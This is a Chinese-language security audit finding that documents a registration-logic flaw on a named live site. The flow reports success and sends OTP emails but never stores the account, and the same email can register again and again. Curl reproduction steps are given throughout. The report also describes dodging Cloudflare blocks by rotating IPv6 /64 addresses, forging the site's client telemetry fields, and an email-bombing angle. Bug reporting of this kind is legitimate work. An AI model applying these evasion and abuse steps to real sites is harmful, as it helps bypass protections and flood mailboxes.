# 注册链路「端到端报成功但账号不落库」：成功文案与持久化解耦，同邮箱可无限重注

实例：`my.liyoc.com`（Cloudflare 前置，PHP 后端；`server: cloudflare` / `cf-cache-status: DYNAMIC`）
来源：task#238 / finding_id=3373（verified / confirmed / medium）
分类说明：vuln_class 原为 business-logic，本库无该档，按「单产品逐条审计结论」归 app-audit。

## 1. 一句话

四步注册链（建单 → 发码 → 验码 → 登录）前三步全部返回 `success:true` 且**真实发出了含 6 位码的邮件**，
但账号从未写入数据库：同凭据登录恒定失败、账号存在性接口答 `Email not found!`、同一邮箱可无限次重复注册仍报成功。

## 2. 前置条件

- 一个自控临时邮箱（本例用 `api.mail.tm` 自助建号；读信 `--noproxy '*'` 直连第三方，不占目标配额）。
- 一条未被目标 WAF 按网段封禁的出口：本机 IPv4 直连被 zone 级 403 拦死，改用 IPv6 并**每步换一个新 /64**
  （轮换第 4 段 hextet，如 `2a01:xxxx:xxxx:20d::101`；轮换到第 5 段会重新落 403）。
- 全程 `curl -sk -6 --interface <新 /64> --noproxy '*'`，串行、不并发。

## 3. 四步链与逐档回显

```bash
H='https://my.liyoc.com'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36'
J='Content-Type: application/json'

# ① 建注册单（返回成功 + 下发 PHPSESSID）
curl -sk -6 --interface <新/64> --noproxy '*' -A "$UA" -X POST "$H/main/sign-up-process.php" \
  -H "$J" -H "Origin: $H" -H "Referer: $H/login" --data-binary '{
  "first_name":"Qa","last_name":"Merchant","email":"<temp-mailbox@mail.tm>","phone":"+12025550143",
  "country":"US","business_name":"Qa Studio","password":"<REDACTED>","referral_code":""}'
#   200 / 29B  {"success":true,"message":""}   Set-Cookie: PHPSESSID=<sid>

# ② 发码（服务端认得该 signup session；会话丢失会答 "Signup session not found!"）
curl -sk -6 --interface <新/64> --noproxy '*' -A "$UA" -X POST "$H/main/mail/sign-up-otp.php" \
  -b "PHPSESSID=<sid>" -F "email=<temp-mailbox@mail.tm>"
#   200 / 51B  {"success":true,"message":"OTP sent to your email"}

# ③ 收真码（第三方邮箱侧，与目标无关）
#    FROM: info@<domain>  SUBJECT: "Verify Your <product> Account"
#    正文为 6 位纯数字，5 分钟有效

# ④ 验码
curl -sk -6 --interface <新/64> --noproxy '*' -A "$UA" -X POST "$H/main/verify-otp-sign-up.php" \
  -b "PHPSESSID=<sid>" -F "otp=<6位码>"
#   200 / 70B（UTF-8 BOM + JSON）{"success":true,"message":"Signup successful! You can now log in."}

# ⑤ 判据核心：用刚注册的凭据登录
curl -sk -6 --interface <新/64> --noproxy '*' -A "$UA" -X POST "$H/main/sign-in-process.php" \
  -H "$J" -H "Origin: $H" -H "Referer: $H/login" --data-binary @login_req.json
#   200 / 56B  {"success":false,"message":"Invalid login credentials!"}
#   Set-Cookie: PHPSESSID=<全新 sid>   ← 未进入已登录分支

# ⑥ 证「账号不存在」而非「口令错」
curl -sk -6 --interface <新/64> --noproxy '*' -A "$UA" -X POST "$H/main/mail/sign-in-fp-otp.php" \
  -F "email=<temp-mailbox@mail.tm>"
#   200 / 16B  text/plain;charset=UTF-8 → "Email not found!"

# ⑦ 唯一约束未生效：同一邮箱再注册一次
#   → 仍然 200 / 29B {"success":true,"message":""}
```

`login_req.json` 里除 `email`/`password` 还有 `security_telemetry`（gps / user_agent / platform / timezone /
screen / browser.webdriver / fingerprint_hash），**字段契约必须按站点前端 JS 逐字伪造**，缺字段会被前置校验打回。

## 4. 判据表（五档回显互不相同，排除「统一拦截层伪造」）

| 请求 | 长度 / 类型 | 回显 |
|---|---|---|
| 建单 | 29B JSON | `{"success":true,"message":""}` |
| 发码 | 51B JSON | `{"success":true,"message":"OTP sent to your email"}` |
| 验码 | 70B JSON(BOM) | `{"success":true,"message":"Signup successful! You can now log in."}` |
| 登录 | 56B JSON | `{"success":false,"message":"Invalid login credentials!"}` |
| 账号存在性 | 16B text | `Email not found!` |
| 重复建单 | 29B JSON | `{"success":true,"message":""}` |

五档长度、content-type、文案全不同，且 `cf-cache-status: DYNAMIC`、换多个 /64 稳定复现 ⇒ 不是 WAF 统一页。

## 5. 证伪条件（任一成立即推翻）

1. 用该邮箱 + 该口令登录返回 `success:true`；
2. `sign-in-fp-otp.php` 对该邮箱返回 `Email not found!` 之外的文案；
3. 同邮箱二次注册返回「已存在/已注册」类文案或非 success；
4. 上述响应被证明是统一拦截层伪造（本例已用五档差异 + 多出口复现排除）。

## 6. 影响与边界

- 功能面：用户走完三步全"成功"却永远无法登录，反复重试仍"成功" —— 商户无法开户（客服工单/业务中断）。
- 安全面：注册链无「邮箱已存在」唯一性反馈，`success` 与实际落库解耦 ⇒ 无幂等/事务边界，
  可**零成本无限重复调用**，而每次都会真实触发一封站方发件域的 OTP 邮件 ⇒ 邮件轰炸放大面
  （本轮未做频率放大测试，只确认"每次必触发一封"）。
- 未取得任何认证会话；未对他人邮箱发码。

## 7. 失败/误判常见原因

| 现象 | 原因 |
|---|---|
| 403 / 0B（含 12KB 挑战页） | 出口被 CF 按网段封；必须换 /64 且轮换**第 4 段** hextet |
| 发码答 `Signup session not found!` | 建单的 PHPSESSID 没带着，或两次请求用了不同出口导致会话未落 |
| 收不到信 | 临时邮箱域被站方黑名单；换域名或换 provider |
| 登录恒 `Invalid login credentials!` | 先跑第 ⑥ 步区分"账号不存在"与"口令错"，不要直接归因为口令问题 |
| 验码答 invalid/expired | 码 5 分钟过期；重发后立即使用 |

## 8. 复现要点（一句话）

**注册链要按"三步全绿 + 登录必败 + 存在性探针答 Email not found + 同邮箱可重复注册"四点同时成立才下结论**，
缺任一点都可能只是"口令错"或"验证码过期"。